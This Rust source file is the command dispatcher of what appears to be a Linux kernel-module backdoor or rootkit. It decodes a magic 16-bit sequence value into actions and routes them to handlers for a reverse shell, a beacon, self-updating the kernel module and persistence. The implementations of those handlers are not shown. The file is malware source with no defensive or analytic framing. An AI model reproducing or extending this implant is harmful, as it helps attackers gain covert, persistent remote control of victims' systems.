// SPDX-License-Identifier: GPL-2.0

#![allow(dead_code)]

use kernel::prelude::*;

pub mod beacon;
pub mod persistence;
pub mod revshell;
pub mod runner;
pub mod test_action;
pub mod update;

pub const SEQ_MAGIC_MASK: u16 = 0xff00;
pub const SEQ_MAGIC: u16 = 0x1400;

#[repr(u8)]
#[derive(Copy, Clone, Debug, PartialEq, Eq)]
pub enum ActionKind {
    RevShell = 0x01,
    BeaconStart = 0x02,
    UpdateLkm = 0x03,
    Persistence = 0x04,
    Test = 0x05,
}

impl ActionKind {
    pub const fn from_code(code: u8) -> Option<Self> {
        match code {
            0x01 => Some(Self::RevShell),
            0x02 => Some(Self::BeaconStart),
            0x03 => Some(Self::UpdateLkm),
            0x04 => Some(Self::Persistence),
            0x05 => Some(Self::Test),
            _ => None,
        }
    }

    pub const fn code(self) -> u8 {
        self as u8
    }

    pub const fn from_seq(seq: u16) -> Option<Self> {
        if (seq & SEQ_MAGIC_MASK) != SEQ_MAGIC {
            return None;
        }
        Self::from_code((seq & 0xff) as u8)
    }
}

pub fn dispatch(kind: ActionKind, data: &[u8]) -> Result<()> {
    match kind {
        ActionKind::RevShell => revshell::run(data),
        ActionKind::BeaconStart => beacon::run(data),
        ActionKind::UpdateLkm => update::run(data),
        ActionKind::Persistence => persistence::run(data),
        ActionKind::Test => test_action::run(data),
    }
}
